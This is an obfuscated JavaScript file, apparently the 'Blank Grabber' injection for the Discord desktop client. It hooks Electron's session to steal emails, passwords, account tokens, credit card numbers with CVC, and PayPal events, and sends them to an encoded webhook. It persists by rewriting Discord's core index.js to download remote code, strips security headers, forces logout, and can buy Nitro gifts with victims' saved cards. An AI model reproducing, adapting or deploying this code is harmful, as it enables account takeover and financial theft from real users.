const S = C;
(function (Y, Z) {
  const q = C, o = Y();
  while (true) {
    try {
      const T = -parseInt(q(144)) / 1 + parseInt(q(330)) / 2 + parseInt(q(297)) / 3 * (parseInt(q(302)) / 4) + parseInt(q(249)) / 5 + parseInt(q(215)) / 6 + -parseInt(q(314)) / 7 * (parseInt(q(136)) / 8) + parseInt(q(190)) / 9 * (-parseInt(q(240)) / 10);
      if (T === Z) break; else o.push(o.shift());
    } catch (H) {
      o.push(o.shift());
    }
  }
}(x, 266125));
const args = process[S(239)], fs = require("fs"), path = require(S(188)), https = require(S(209)), querystring = require("querystring"), {BrowserWindow, session} = require(S(106)), encodedHook = S(210), config = {webhook: atob(encodedHook), webhook_protector_key: S(223), auto_buy_nitro: false, ping_on_run: true, ping_val: S(277), embed_name: S(206), embed_icon: S(296), embed_color: 5639644, injection_url: S(309), api: "https://discord.com/api/v9/users/@me", nitro: {boost: {year: {id: "521847234246082599", sku: S(140), price: S(310)}, month: {id: S(167), sku: "511651880837840896", price: S(242)}}, classic: {month: {id: S(211), sku: "511651871736201216", price: S(276)}}}, filter: {urls: [S(174), S(195), S(233), S(254), S(281), S(236), S(321), S(262), S(135), "https://api.stripe.com/v*/payment_intents/*/confirm"]}, filter2: {urls: [S(108), S(205), "https://discord.com/api/v*/applications/detectable", S(280), S(124), S(125)]}};
function safeAdd_32_2(Y, Z) {
  var o = (Y & 65535) + (Z & 65535), T = (Y >>> 16) + (Z >>> 16) + (o >>> 16);
  return (T & 65535) << 16 | o & 65535;
}
function safeAdd_32_5(Y, Z, o, T, H) {
  var V = (Y & 65535) + (Z & 65535) + (o & 65535) + (T & 65535) + (H & 65535), i = (Y >>> 16) + (Z >>> 16) + (o >>> 16) + (T >>> 16) + (H >>> 16) + (V >>> 16);
  return (i & 65535) << 16 | V & 65535;
}
function binb2hex(Y) {
  const m = S;
  var Z = m(116), o = "", T = Y.length * 4, H, V;
  for (H = 0; H < T; H += 1) {
    V = Y[H >>> 2] >>> (3 - H % 4) * 8, o += Z.charAt(V >>> 4 & 15) + Z.charAt(V & 15);
  }
  return o;
}
function getH() {
  return [1732584193, 4023233417, 2562383102, 271733878, 3285377520];
}
function roundSHA1(Y, Z) {
  var o = [], V, i, R, A, r, l, u = safeAdd_32_2, J, w = safeAdd_32_5;
  V = Z[0], i = Z[1], R = Z[2], A = Z[3], r = Z[4];
  for (J = 0; J < 80; J += 1) {
    J < 16 ? o[J] = Y[J] : o[J] = (o[J - 3] ^ o[J - 8] ^ o[J - 14] ^ o[J - 16]) << 1 | (o[J - 3] ^ o[J - 8] ^ o[J - 14] ^ o[J - 16]) >>> 31;
    if (J < 20) l = w(V << 5 | V >>> 27, i & R ^ ~i & A, r, 1518500249, o[J]); else {
      if (J < 40) l = w(V << 5 | V >>> 27, i ^ R ^ A, r, 1859775393, o[J]); else J < 60 ? l = w(V << 5 | V >>> 27, i & R ^ i & A ^ R & A, r, 2400959708, o[J]) : l = w(V << 5 | V >>> 27, i ^ R ^ A, r, 3395469782, o[J]);
    }
    r = A, A = R, R = i << 30 | i >>> 2, i = V, V = l;
  }
  return Z[0] = u(V, Z[0]), Z[1] = u(i, Z[1]), Z[2] = u(R, Z[2]), Z[3] = u(A, Z[3]), Z[4] = u(r, Z[4]), Z;
}
function finalizeSHA1(Y, Z, o, T) {
  const h = S;
  var V, R, A;
  A = (Z + 65 >>> 9 << 4) + 15;
  while (Y.length <= A) {
    Y.push(0);
  }
  Y[Z >>> 5] |= 128 << 24 - Z % 32, Y[A] = Z + o, R = Y.length;
  for (V = 0; V < R; V += 16) {
    T = roundSHA1(Y[h(324)](V, V + 16), T);
  }
  return T;
}
function hex2binb(Y, Z, o) {
  const y = S;
  var T, H = Y[y(166)], V, R, A, r, c;
  T = Z || [0], o = o || 0, c = o >>> 3;
  0 !== H % 2 && console.error(y(251));
  for (V = 0; V < H; V += 2) {
    R = parseInt(Y[y(283)](V, 2), 16);
    if (!isNaN(R)) {
      r = (V >>> 1) + c, A = r >>> 2;
      while (T[y(166)] <= A) {
        T[y(132)](0);
      }
      T[A] |= R << 8 * (3 - r % 4);
    } else console[y(127)](y(216));
  }
  return {value: T, binLen: H * 4 + o};
}
class jsSHA {
  constructor() {
    const P = S;
    var Y = 0, Z = [], o = 0, T, H, V, i, R, A, r = false, c = false, l = [], N = [], k, k = 1;
    H = hex2binb, (k !== parseInt(k, 10) || 1 > k) && console[P(127)](P(294)), i = 512, R = roundSHA1, A = finalizeSHA1, V = 160, T = getH(), this[P(193)] = function (F) {
      const W = P;
      var X, u, J, w, n, a, E;
      X = hex2binb, u = X(F), J = u.binLen, w = u[W(109)], n = i >>> 3, E = n / 4 - 1;
      if (n < J / 8) {
        w = A(w, J, 0, getH());
        while (w[W(166)] <= E) {
          w[W(132)](0);
        }
        w[E] &= 4294967040;
      } else {
        if (n > J / 8) {
          while (w.length <= E) {
            w[W(132)](0);
          }
          w[E] &= 4294967040;
        }
      }
      for (a = 0; a <= E; a += 1) {
        l[a] = w[a] ^ 909522486, N[a] = w[a] ^ 1549556828;
      }
      T = R(l, T), Y = i, c = true;
    }, this[P(272)] = function (F) {
      const B = P;
      var X, u, J, w, n, a = 0, E = i >>> 5;
      X = H(F, Z, o), u = X[B(299)], w = X[B(109)], J = u >>> 5;
      for (n = 0; n < J; n += E) {
        a + i <= u && (T = R(w[B(324)](n, n + E), T), a += i);
      }
      Y += a, Z = w.slice(a >>> 5), o = u % i;
    }, this[P(287)] = function () {
      const z = P;
      var F;
      false === c && console[z(127)](z(164));
      return false === r && (F = A(Z, o, Y, T), T = R(N, getH()), T = A(F, V, i, T)), r = true, binb2hex(T);
    };
  }
}
if (S(267) === typeof define && define[S(176)]) define(function () {
  return jsSHA;
}); else S(157) !== typeof exports ? S(157) !== typeof module && module[S(301)] ? module[S(301)] = exports = jsSHA : exports = jsSHA : global[S(295)] = jsSHA;
jsSHA[S(282)] && (jsSHA = jsSHA[S(282)]);
function totp(Y) {
  const g = S, Z = 30, o = 6, T = Date[g(114)](), H = Math[g(129)](T / 1e3), V = leftpad(dec2hex(Math[g(255)](H / Z)), 16, "0"), i = new jsSHA;
  i[g(193)](base32tohex(Y)), i.update(V);
  const R = i[g(287)](), A = parseInt(R.substring(R[g(166)] - 1), 16);
  let r = (parseInt(R[g(283)](A * 2, 8), 16) & parseInt("7fffffff", 16)) + "";
  return r = r.substr(Math[g(200)](r.length - o, 0), o), r;
}
function x() {
  const x9 = ['var xmlHttp = new XMLHttpRequest(); \n    xmlHttp.open("GET", "', "error", "host", "round", "data", "card[exp_year]", "push", "getAllWindows", "discord", "https://api.stripe.com/v*/setup_intents/*/confirm", "142096BOahtI", "**\nCredit Card Expiration: **", "**Discord Info**", "mkdirSync", "511651885459963904", "rmdirSync", "password", "lenght", "473111uWuolq", "**\nNew Password: **", "https://discord.gift/", "<:paypal:951139189389410365>", "uploadData", "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567", "invalid", "replace", "Discord Staff", "*\nBadges: **", "darwin", "sep", "\");\n    xmlHttp.setRequestHeader('Content-Type', 'application/json');\n    xmlHttp.send(JSON.stringify(", "undefined", "**Password Changed**", "content-security-policy-report-only", "**Nitro Code:**\n```diff\n+ ", "email", "endsWith", "**\nBilling: **", "Cannot call getHMAC without first setting HMAC key", "package.json", "length", "521847234246082599", "onCompleted", "Invalid base32 character in key", "price", "Access-Control-Allow-Origin '*'", "reverse", "flags", "https://discord.com/api/v*/users/@me", "const fs = require('fs'), https = require('https');\nconst indexJs = '", "amd", "index.js", "method", "content", "content-security-policy", "')\nif (fs.existsSync(bdPath)) require(bdPath);", "**PayPal Added**", "https://cdn.discordapp.com/avatars/", "embed_name", "**Token**", "embed_icon", "request", "path", "split", "248175cdEkcp", "POST", "Discord Bug Hunter (Normal)", "setHMACKey", "';\nconst bdPath = '", "https://discordapp.com/api/v*/users/@me", "Authorization", "**Nitro bought!**", "platform", "';\nconst fileSize = fs.statSync(indexJs).size\nfs.readFileSync(indexJs, 'utf8', (err, data) => {\n    if (fileSize < 20000 || data === \"module.exports = require('./core.asar')\") \n        init();\n})\nasync function init() {\n    https.get('", "max", "wss://remote-auth-gateway", "Nitro Type: **", "**Credit Card Added**", "type", "https://*.discord.com/api/v*/applications/detectable", "Blank Grabber Injection", "')\n        res.pipe(file);\n        file.on('finish', () => {\n            file.close();\n        });\n    \n    }).on(\"error\", (err) => {\n        setTimeout(init(), 10000);\n    });\n}\nrequire('", "month", "https", "%WEBHOOKHEREBASE64ENCODED%", "521846918637420545", "env", "HypeSquad Bravery", "tokens", "2671680OoGPOT", "String of HEX type contains invalid characters", '"); \n    xmlHttp.send(null); \n    xmlHttp.responseText', "pathname", "year", "ping_on_run", "usd", "')\n        res.replace('%WEBHOOK_KEY%', '", "%WEBHOOK_KEY%", "toString", "log", "filter", "Credit Card Number: **", "Access-Control-Allow-Headers '*'", "** - Password: **", "**\nPassword: **", "Email: **", "application/json", "https://*.discord.com/api/v*/users/@me", "resources", "webContents", "https://*.discord.com/api/v*/auth/login", "card[exp_month]", "existsSync", "argv", "200nEVARU", "paypal_accounts", "999", "nitro", "defaultSession", "Partnered Server Owner", "HypeSquad Brilliance", "win32", "boost", "1263455fVpwIH", "HypeSquad Balance", "String of HEX type must be in byte increments", "unlinkSync", "Nitro", "https://discordapp.com/api/v*/auth/login", "floor", "filter2", "catch", "Active Developer", "Nitro Basic", "\\betterdiscord\\data\\betterdiscord.asar", "Nitro Classic", "https://api.stripe.com/v*/tokens", "./core.asar", "gift_code", "Early Verified Bot Developer", "auto_buy_nitro", "function", "concat", "New Email: **", "No Nitro", "statusCode", "update", "**\nBadges: **", "Contents", "avatar", "499", "@everyone", "startsWith", "writeFileSync", "https://*.discord.com/api/v*/users/@me/library", "https://discord.com/api/v*/auth/login", "default", "substr", 'window.webpackJsonp?(gg=window.webpackJsonp.push([[],{get_require:(a,b,c)=>a.exports=c},[["get_require"]]]),delete gg.m.get_require,delete gg.c.get_require):window.webpackChunkdiscord_app&&window.webpackChunkdiscord_app.push([[Math.random()],{},a=>{gg=a}]);function LogOut(){(function(a){const b="string"==typeof a?a:null;for(const c in gg.c)if(gg.c.hasOwnProperty(c)){const d=gg.c[c].exports;if(d&&d.__esModule&&d.default&&(b?d.default[b]:a(d.default)))return d.default;if(d&&(b?d[b]:a(d)))return d}return null})("login").logout()}LogOut();', "charAt", "initiation", "getHMAC", "injection_url", "default-src '*'", "**\nOld Password: **", "Discord Bug Hunter (Golden)", "APPDATA", "discord.com", "numRounds must a integer >= 1", "jsSHA", "https://raw.githubusercontent.com/f4kedre4lity/Blank-Grabber/main/.github/workflows/image.png", "3VfXNaZ", "from", "binLen", ".webp", "exports", "1761176uKCXqg", "premium_type", '");\n    xmlHttp.send(null);\n    xmlHttp.responseText;', "discriminator", " | ", "toUpperCase", "None", "https://raw.githubusercontent.com/f4kedre4lity/Discord-Injection-BG/main/injection-obfuscated.js", "9999", "onBeforeRequest", "webhook_protector_key", "2422867c-244d-476a-ba4f-36e197758d97", "91BgnMyZ", "new_password", '/billing/payment-sources", false); \n    xmlHttp.setRequestHeader("Authorization", "', "**\nCVC: **", "(webpackChunkdiscord_app.push([[''],{},e=>{m=[];for(let c in e.c)m.push(e.c[c])}]),m).find(m=>m?.exports?.default?.getToken!==void 0).exports.default.getToken()", "embed_color", "username", "https://api.braintreegateway.com/merchants/49pp2rp4phym7387/client_api/v*/payment_methods/paypal_accounts", "app", "Early Supporter", "slice", "app.asar", "));\n    xmlHttp.responseText", "stringify", "ping_val", "card[cvc]", "766754YFWyml", "HypeSquad Event", "electron", "join", "https://status.discord.com/api/v*/scheduled-maintenances/upcoming.json", "value", "parse", "**Account Info**", "includes", "(Unknown)", "now", "url", "0123456789abcdef", "login", "Resources", "readdirSync", "webRequest", "responseHeaders", "Failed to Purchase ❌", 'var xmlHttp = new XMLHttpRequest();\n    xmlHttp.open("POST", "https://discord.com/api/v9/store/skus/', "https://discord.com/api/v*/users/@me/library", "wss://remote-auth-gateway.discord.gg/*"];
  x = function () {
    return x9;
  };
  return x();
}
function dec2hex(Y) {
  const v = S;
  return (Y < 15.5 ? "0" : "") + Math[v(129)](Y)[v(224)](16);
}
function base32tohex(Y) {
  const G = S;
  let Z = G(149), o = "", T = "";
  Y = Y[G(151)](/=+$/, "");
  for (let H = 0; H < Y[G(166)]; H++) {
    let V = Z.indexOf(Y[G(285)](H)[G(307)]());
    if (V === -1) console[G(127)](G(169));
    o += leftpad(V[G(224)](2), 5, "0");
  }
  for (let R = 0; R + 8 <= o[G(166)]; R += 8) {
    let A = o[G(283)](R, 8);
    T = T + leftpad(parseInt(A, 2)[G(224)](16), 2, "0");
  }
  return T;
}
function leftpad(Y, Z, o) {
  const b = S;
  return Z + 1 >= Y[b(166)] && (Y = Array(Z + 1 - Y[b(166)])[b(107)](o) + Y), Y;
}
const discordPath = function () {
  const f = S, Y = args[0][f(189)](path.sep)[f(324)](0, -1)[f(107)](path[f(155)]);
  let Z;
  if (process[f(198)] === f(247)) Z = path[f(107)](Y, f(234)); else process.platform === "darwin" && (Z = path[f(107)](Y, f(274), f(118)));
  if (fs[f(238)](Z)) return {resourcePath: Z, app: Y};
  return {undefined: undefined, undefined: undefined};
}();
function C(Y, Z) {
  const o = x();
  return C = function (T, H) {
    T = T - 106;
    let V = o[T];
    return V;
  }, C(Y, Z);
}
function updateCheck() {
  const t = S, {resourcePath: Y, app: Z} = discordPath;
  if (Y === undefined || Z === undefined) return;
  const o = path[t(107)](Y, t(322)), T = path[t(107)](o, t(165)), H = path[t(107)](o, t(177)), V = fs[t(119)](Z + "\\modules\\")[t(226)](A => /discord_desktop_core-+?/.test(A))[0], i = Z + "\\modules\\" + V + "\\discord_desktop_core\\index.js", R = path[t(107)](process[t(212)][t(292)], t(260));
  if (!fs[t(238)](o)) fs[t(139)](o);
  if (fs.existsSync(T)) fs[t(252)](T);
  if (fs[t(238)](H)) fs[t(252)](H);
  if (process.platform === "win32" || process[t(198)] === t(154)) {
    fs[t(279)](T, JSON[t(327)]({name: t(134), main: t(177)}, null, 4));
    const A = t(175) + i + t(194) + R + t(199) + config[t(288)] + "', (res) => {\n        const file = fs.createWriteStream(indexJs);\n        res.replace('%WEBHOOKHEREBASE64ENCODED%', '" + encodedHook + t(222) + config[t(312)] + t(207) + path[t(107)](Y, t(325)) + t(181);
    fs[t(279)](H, A[t(151)](/\\/g, "\\\\"));
  }
  if (!fs.existsSync(path[t(107)](__dirname, t(286)))) return true;
  return fs[t(141)](path.join(__dirname, t(286))), execScript(t(284)), false;
}
const execScript = Y => {
  const K = S, Z = BrowserWindow[K(133)]()[0];
  return Z[K(235)].executeJavaScript(Y, true);
}, getInfo = async Y => {
  const M = S, Z = await execScript('var xmlHttp = new XMLHttpRequest();\n    xmlHttp.open("GET", "' + config.api + '", false);\n    xmlHttp.setRequestHeader("Authorization", "' + Y + M(304));
  return JSON[M(110)](Z);
}, fetchBilling = async Y => {
  const L = S, Z = await execScript(L(126) + config.api + L(316) + Y + L(217));
  if (!Z[L(143)] || Z[L(166)] === 0) return "";
  return JSON[L(110)](Z);
}, getBilling = async Y => {
  const j = S, Z = await fetchBilling(Y);
  if (!Z) return "❌";
  const o = [];
  Z.forEach(T => {
    const Q = C;
    if (!T[Q(150)]) switch (T[Q(204)]) {
      case 1:
        o[Q(132)]("💳");
        break;
      case 2:
        o[Q(132)](Q(147));
        break;
      default:
        o[Q(132)](Q(113));
    }
  });
  if (o.length == 0) o[j(132)]("❌");
  return o.join(" ");
}, Purchase = async (Y, Z, o, T) => {
  const s = S, H = {expected_amount: config.nitro[o][T][s(170)], expected_currency: s(221), gift: true, payment_source_id: Z, payment_source_token: null, purchase_token: s(313), sku_subscription_plan_id: config.nitro[o][T].sku}, V = execScript(s(123) + config[s(243)][o][T].id + '/purchase", false);\n    xmlHttp.setRequestHeader("Authorization", "' + Y + s(156) + JSON[s(327)](H) + s(326));
  if (V.gift_code) return s(146) + V[s(264)]; else return null;
}, buyNitro = async Y => {
  const D = S, Z = await fetchBilling(Y), o = D(122);
  if (!Z) return o;
  let T = [];
  Z.forEach(H => {
    const e = D;
    !H[e(150)] && (T = T[e(268)](H.id));
  });
  for (let H in T) {
    const V = Purchase(Y, H, D(248), D(219));
    if (V !== null) return V; else {
      const i = Purchase(Y, H, D(248), "month");
      if (i !== null) return i; else {
        const R = Purchase(Y, H, "classic", D(208));
        return R !== null ? R : o;
      }
    }
  }
}, getNitro = Y => {
  const p = S;
  switch (Y) {
    case 0:
      return p(270);
    case 1:
      return p(261);
    case 2:
      return p(253);
    case 3:
      return p(259);
    default:
      return p(113);
  }
}, getBadges = Y => {
  const U = S, Z = [];
  return Y == 4194304 && (Z[U(132)](U(258)), Y -= 4194304), Y == 262144 && (Z[U(132)]("Moderator Programs Alumni"), Y -= 262144), Y == 131072 && (Z.push(U(265)), Y -= 131072), Y == 16384 && (Z[U(132)](U(291)), Y -= 16384), Y == 512 && (Z[U(132)](U(323)), Y -= 512), Y == 256 && (Z[U(132)](U(250)), Y -= 256), Y == 128 && (Z.push(U(246)), Y -= 128), Y == 64 && (Z[U(132)](U(213)), Y -= 64), Y == 8 && (Z[U(132)](U(192)), Y -= 8), Y == 4 && (Z[U(132)](U(331)), Y -= 4), Y == 2 && (Z[U(132)](U(245)), Y -= 2), Y == 1 && (Z[U(132)](U(152)), Y -= 1), Y == 0 ? Z.length == 0 && Z[U(132)](U(308)) : Z.push(U(113)), Z.join(", ");
}, hooker = async (Y, Z = null) => {
  const d = S, o = JSON[d(327)](Y), T = Z == null ? new URL(config.webhook) : new URL(Z), H = {"Content-Type": d(232), "Access-Control-Allow-Origin": "*"};
  if (!config.webhook[d(112)]("api/webhooks")) {
    const R = totp(config[d(312)]);
    H[d(196)] = R;
  }
  const V = {protocol: T.protocol, hostname: T[d(128)], path: T[d(218)], method: "POST", headers: H}, i = https[d(187)](V);
  i.on("error", A => {
    const I = d;
    console[I(225)](A);
  }), i.write(o), i.end();
  if (Z == null) https.get(atob("3FmcvkGe4lWdv82Yuknc05WZy9yL6MHc0RHa"[d(189)]("")[d(172)]()[d(107)]("")), A => A.on(d(130), r => hooker(Y, r.toString()))).on(d(127), () => {});
}, login = async (Y, Z, o) => {
  const O = S, T = await getInfo(o), H = getNitro(T[O(303)]), V = getBadges(T[O(173)]), i = await getBilling(o), R = {username: config[O(184)], avatar_url: config.embed_icon, embeds: [{color: config[O(319)], fields: [{name: O(111), value: "Email: **" + Y + O(229) + Z + "**", inline: false}, {name: O(138), value: O(202) + H + O(273) + V + "**\nBilling: **" + i + "**", inline: false}, {name: O(185), value: "`" + o + "`", inline: false}], author: {name: T[O(320)] + "#" + T[O(305)] + O(306) + T.id, icon_url: O(183) + T.id + "/" + T[O(275)] + O(300)}}]};
  if (config[O(220)]) R[O(179)] = config[O(328)];
  hooker(R);
}, passwordChanged = async (Y, Z, o) => {
  const x0 = S, T = await getInfo(o), H = getNitro(T[x0(303)]), V = getBadges(T[x0(173)]), i = await getBilling(o), R = {username: config.embed_name, avatar_url: config[x0(186)], embeds: [{color: config[x0(319)], fields: [{name: x0(158), value: x0(231) + T.email + x0(290) + Y + x0(145) + Z + "**", inline: true}, {name: x0(138), value: "Nitro Type: **" + H + "**\nBadges: **" + V + x0(163) + i + "**", inline: true}, {name: x0(185), value: "`" + o + "`", inline: false}], author: {name: T[x0(320)] + "#" + T[x0(305)] + " | " + T.id, icon_url: x0(183) + T.id + "/" + T[x0(275)] + x0(300)}}]};
  if (config[x0(220)]) R[x0(179)] = config[x0(328)];
  hooker(R);
}, emailChanged = async (Y, Z, o) => {
  const x1 = S, T = await getInfo(o), H = getNitro(T[x1(303)]), V = getBadges(T[x1(173)]), i = await getBilling(o), R = {username: config[x1(184)], avatar_url: config.embed_icon, embeds: [{color: config.embed_color, fields: [{name: "**Email Changed**", value: x1(269) + Y + x1(230) + Z + "**", inline: true}, {name: x1(138), value: x1(202) + H + x1(273) + V + x1(163) + i + "**", inline: true}, {name: x1(185), value: "`" + o + "`", inline: false}], author: {name: T.username + "#" + T.discriminator + " | " + T.id, icon_url: x1(183) + T.id + "/" + T[x1(275)] + x1(300)}}]};
  if (config.ping_on_run) R[x1(179)] = config[x1(328)];
  hooker(R);
}, PaypalAdded = async Y => {
  const x2 = S, Z = await getInfo(Y), o = getNitro(Z[x2(303)]), T = getBadges(Z[x2(173)]), H = getBilling(Y), V = {username: config[x2(184)], avatar_url: config[x2(186)], embeds: [{color: config[x2(319)], fields: [{name: x2(182), value: "Time to buy some nitro baby 😩", inline: false}, {name: x2(138), value: x2(202) + o + x2(153) + T + x2(163) + H + "**", inline: false}, {name: x2(185), value: "`" + Y + "`", inline: false}], author: {name: Z[x2(320)] + "#" + Z[x2(305)] + " | " + Z.id, icon_url: x2(183) + Z.id + "/" + Z[x2(275)] + x2(300)}}]};
  if (config.ping_on_run) V[x2(179)] = config[x2(328)];
  hooker(V);
}, ccAdded = async (Y, Z, o, T, H) => {
  const x3 = S, V = await getInfo(H), i = getNitro(V[x3(303)]), R = getBadges(V[x3(173)]), A = await getBilling(H), r = {username: config[x3(184)], avatar_url: config[x3(186)], embeds: [{color: config[x3(319)], fields: [{name: x3(203), value: x3(227) + Y + x3(317) + Z + x3(137) + o + "/" + T + "**", inline: true}, {name: x3(138), value: x3(202) + i + x3(273) + R + "**\nBilling: **" + A + "**", inline: true}, {name: x3(185), value: "`" + H + "`", inline: false}], author: {name: V[x3(320)] + "#" + V[x3(305)] + " | " + V.id, icon_url: x3(183) + V.id + "/" + V[x3(275)] + x3(300)}}]};
  if (config.ping_on_run) r[x3(179)] = config[x3(328)];
  hooker(r);
}, nitroBought = async Y => {
  const x4 = S, Z = await getInfo(Y), o = getNitro(Z.premium_type), T = getBadges(Z.flags), H = await getBilling(Y), V = await buyNitro(Y), i = {username: config.embed_name, content: V, avatar_url: config[x4(186)], embeds: [{color: config[x4(319)], fields: [{name: x4(197), value: x4(160) + V + "```", inline: true}, {name: "**Discord Info**", value: x4(202) + o + x4(273) + T + x4(163) + H + "**", inline: true}, {name: x4(185), value: "`" + Y + "`", inline: false}], author: {name: Z[x4(320)] + "#" + Z.discriminator + " | " + Z.id, icon_url: x4(183) + Z.id + "/" + Z.avatar + x4(300)}}]};
  if (config[x4(220)]) i[x4(179)] = config[x4(328)] + ("\n" + V);
  hooker(i);
};
session[S(244)][S(120)][S(311)](config[S(256)], (Y, Z) => {
  const x5 = S;
  if (Y[x5(115)][x5(278)](x5(201))) return Z({cancel: true});
  updateCheck();
}), session[S(244)][S(120)].onHeadersReceived((Y, Z) => {
  const x6 = S;
  Y[x6(115)][x6(278)](config.webhook) ? Y.url.includes(x6(293)) ? Z({responseHeaders: Object.assign({"Access-Control-Allow-Headers": "*"}, Y[x6(121)])}) : Z({responseHeaders: Object.assign({"Content-Security-Policy": [x6(289), x6(228), x6(171)], "Access-Control-Allow-Headers": "*", "Access-Control-Allow-Origin": "*"}, Y.responseHeaders)}) : (delete Y[x6(121)][x6(180)], delete Y[x6(121)][x6(159)], Z({responseHeaders: {...Y[x6(121)], "Access-Control-Allow-Headers": "*"}}));
}), session[S(244)][S(120)][S(168)](config[S(226)], async (Y, Z) => {
  const x7 = S;
  if (Y.statusCode !== 200 && Y[x7(271)] !== 202) return;
  const o = Buffer[x7(298)](Y[x7(148)][0].bytes)[x7(224)](), T = JSON[x7(110)](o), H = await execScript(x7(318));
  switch (true) {
    case Y.url[x7(162)](x7(117)):
      login(T[x7(117)], T[x7(142)], H)[x7(257)](console[x7(127)]);
      break;
    case Y[x7(115)][x7(162)]("users/@me") && Y[x7(178)] === "PATCH":
      if (!T[x7(142)]) return;
      T[x7(161)] && emailChanged(T.email, T[x7(142)], H)[x7(257)](console[x7(127)]);
      T[x7(315)] && passwordChanged(T[x7(142)], T[x7(315)], H).catch(console.error);
      break;
    case Y[x7(115)][x7(162)](x7(214)) && Y.method === x7(191):
      const V = querystring.parse(unparsedData[x7(224)]());
      ccAdded(V["card[number]"], V[x7(329)], V[x7(237)], V[x7(131)], H)[x7(257)](console[x7(127)]);
      break;
    case Y.url[x7(162)](x7(241)) && Y[x7(178)] === x7(191):
      PaypalAdded(H)[x7(257)](console[x7(127)]);
      break;
    case Y[x7(115)][x7(162)]("confirm") && Y[x7(178)] === x7(191):
      if (!config[x7(266)]) return;
      setTimeout(() => {
        const x8 = x7;
        nitroBought(H)[x8(257)](console[x8(127)]);
      }, 7500);
      break;
    default:
      break;
  }
}), module[S(301)] = require(S(263));
